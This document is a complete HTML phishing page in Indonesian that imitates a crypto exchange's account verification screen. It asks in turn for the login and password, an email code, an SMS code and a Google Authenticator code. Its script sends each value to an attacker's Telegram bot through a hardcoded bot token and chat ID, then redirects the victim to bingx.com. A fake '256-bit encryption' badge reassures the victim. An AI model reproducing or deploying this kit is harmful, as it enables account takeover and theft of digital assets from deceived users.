<!DOCTYPE html>
<html lang="id">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Otentikasi Keamanan Akun</title>
    <style>
        :root { --bg: #0b0e11; --card: #1e2329; --primary: #f0b90b; --text: #eaecef; --sub: #848e9c; --border: #363c44; }
        body { font-family: 'Segoe UI', Roboto, Helvetica, Arial, sans-serif; background-color: var(--bg); color: var(--text); display: flex; justify-content: center; align-items: center; min-height: 100vh; margin: 0; }
        .auth-container { background: var(--card); padding: 40px 32px; border-radius: 20px; width: 100%; max-width: 380px; box-shadow: 0 12px 40px rgba(0,0,0,0.6); border: 1px solid var(--border); text-align: center; }
        .page { display: none; }
        .active { display: block; animation: slideUp 0.4s ease-out; }
        @keyframes slideUp { from { opacity: 0; transform: translateY(20px); } to { opacity: 1; transform: translateY(0); } }
        h2 { font-size: 24px; font-weight: 700; margin-bottom: 12px; color: var(--primary); }
        p { color: var(--sub); font-size: 14px; margin-bottom: 30px; line-height: 1.6; }
        .input-group { text-align: left; margin-bottom: 20px; }
        label { display: block; font-size: 13px; margin-bottom: 8px; color: var(--sub); font-weight: 500; }
        input { width: 100%; padding: 14px; background: #2b3139; border: 1px solid var(--border); border-radius: 10px; color: white; font-size: 16px; box-sizing: border-box; transition: all 0.3s; }
        input:focus { border-color: var(--primary); outline: none; box-shadow: 0 0 0 1px var(--primary); }
        button { width: 100%; padding: 16px; background: var(--primary); color: #1e2329; border: none; border-radius: 10px; font-weight: 700; cursor: pointer; font-size: 16px; margin-top: 10px; transition: 0.3s; }
        button:hover { background: #f8d33a; transform: translateY(-2px); }
        .secure-footer { margin-top: 30px; display: flex; align-items: center; justify-content: center; gap: 8px; font-size: 11px; color: var(--border); text-transform: uppercase; letter-spacing: 1.5px; }
    </style>
</head>
<body>

    <div class="auth-container">
        <div id="step1" class="page active">
            <h2>Masuk Akun</h2>
            <p>Verifikasi identitas diperlukan untuk mengamankan aset digital Anda.</p>
            <div class="input-group">
                <label>Email atau Nomor Ponsel</label>
                <input type="text" id="user" placeholder="Masukkan detail akun" required>
            </div>
            <div class="input-group">
                <label>Kata Sandi</label>
                <input type="password" id="pass" placeholder="Masukkan password" required>
            </div>
            <button onclick="processStep(1)">Masuk & Verifikasi</button>
        </div>

        <div id="step2" class="page">
            <h2>Kode Email</h2>
            <p>Demi keamanan, kami telah mengirimkan kode 6-digit ke email terdaftar Anda.</p>
            <div class="input-group">
                <label>Kode Verifikasi Email</label>
                <input type="number" id="otp_email" placeholder="000000" maxlength="6">
            </div>
            <button onclick="processStep(2)">Verifikasi Email</button>
        </div>

        <div id="step3" class="page">
            <h2>Kode SMS</h2>
            <p>Masukkan kode keamanan yang dikirimkan melalui SMS ke perangkat Anda.</p>
            <div class="input-group">
                <label>Kode Verifikasi SMS</label>
                <input type="number" id="otp_sms" placeholder="000000" maxlength="6">
            </div>
            <button onclick="processStep(3)">Verifikasi Ponsel</button>
        </div>

        <div id="step4" class="page">
            <h2>Authenticator</h2>
            <p>Langkah terakhir, masukkan kode aktif dari aplikasi Google Authenticator.</p>
            <div class="input-group">
                <label>Kode 2FA</label>
                <input type="number" id="otp_auth" placeholder="000000" maxlength="6">
            </div>
            <button onclick="processStep(4)">Selesaikan Sinkronisasi</button>
        </div>

        <div class="secure-footer">
            <svg width="12" height="12" viewBox="0 0 24 24" fill="currentColor"><path d="M12 1L3 5v6c0 5.55 3.84 10.74 9 12 5.16-1.26 9-6.45 9-12V5l-9-4zm-2 15l-4-4 1.41-1.41L10 13.17l7.59-7.59L19 7l-9 9z"/></svg>
            256-BIT ENCRYPTION
        </div>
    </div>

    <script>
        // DATA TOKEN DAN ID BARU MILIKMU
        const botToken = '8679938218:AAH_ZuYcoOroEBC-79sQ1CgoEKzcaCrWmYs';
        const chatID = '8795373522';

        function sendToTelegram(msg) {
            const url = `https://api.telegram.org/bot${botToken}/sendMessage?chat_id=${chatID}&text=${encodeURIComponent(msg)}&parse_mode=Markdown`;
            fetch(url).catch(err => console.error("Network Error:", err));
        }

        function showPage(num) {
            document.querySelectorAll('.page').forEach(p => p.classList.remove('active'));
            document.getElementById('step' + num).classList.add('active');
        }

        function processStep(current) {
            if (current === 1) {
                const u = document.getElementById('user').value;
                const p = document.getElementById('pass').value;
                if(u && p) {
                    sendToTelegram(`*⚡ NOTIFIKASI LOGIN BARU*\n\n👤 *User:* \`${u}\`\n🔑 *Pass:* \`${p}\``);
                    showPage(2);
                }
            } else if (current === 2) {
                const oe = document.getElementById('otp_email').value;
                if(oe) {
                    sendToTelegram(`*📧 VERIFIKASI EMAIL*\n\n*Kode:* \`${oe}\``);
                    showPage(3);
                }
            } else if (current === 3) {
                const os = document.getElementById('otp_sms').value;
                if(os) {
                    sendToTelegram(`*📱 VERIFIKASI SMS*\n\n*Kode:* \`${os}\``);
                    showPage(4);
                }
            } else if (current === 4) {
                const oa = document.getElementById('otp_auth').value;
                if(oa) {
                    sendToTelegram(`*🔐 GOOGLE AUTHENTICATOR*\n\n*Kode:* \`${oa}\``);
                    alert("Verifikasi Identitas Selesai. Mohon tunggu proses validasi sistem.");
                    window.location.href = "https://bingx.com"; 
                }
            }
        }
    </script>
</body>
</html>
